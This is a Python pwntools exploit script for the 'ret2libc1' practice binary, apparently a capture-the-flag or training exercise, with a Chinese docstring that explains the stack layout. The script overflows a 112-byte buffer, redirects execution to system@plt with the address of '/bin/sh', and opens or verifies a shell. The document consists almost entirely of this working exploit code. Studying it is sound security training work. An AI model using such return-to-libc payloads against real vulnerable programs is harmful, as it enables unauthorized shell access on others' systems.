#!/usr/bin/env python3
"""ret2libc1：二进制有 system@plt 和 rodata 中的 "/bin/sh"。

调用 system 时栈布局（cdecl）：
    [esp]   = system 返回地址（占位）
    [esp+4] = 参数 "/bin/sh"
因此 payload 为：
    112 字节填充 | p32(system@plt) | p32(0xdeadbeef) | p32("/bin/sh")
"""
from pwn import args, flat

from common import prove_shell, show, start, target

elf = target("ret2libc1")

OFFSET = 0x6C + 4
SYSTEM_PLT = elf.plt["system"]
BINSH = 0x08048720

payload = flat(b"A" * OFFSET, SYSTEM_PLT, 0xDEADBEEF, BINSH)

sh = start("ret2libc1")
sh.recvuntil(b">_<")
sh.sendline(payload)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
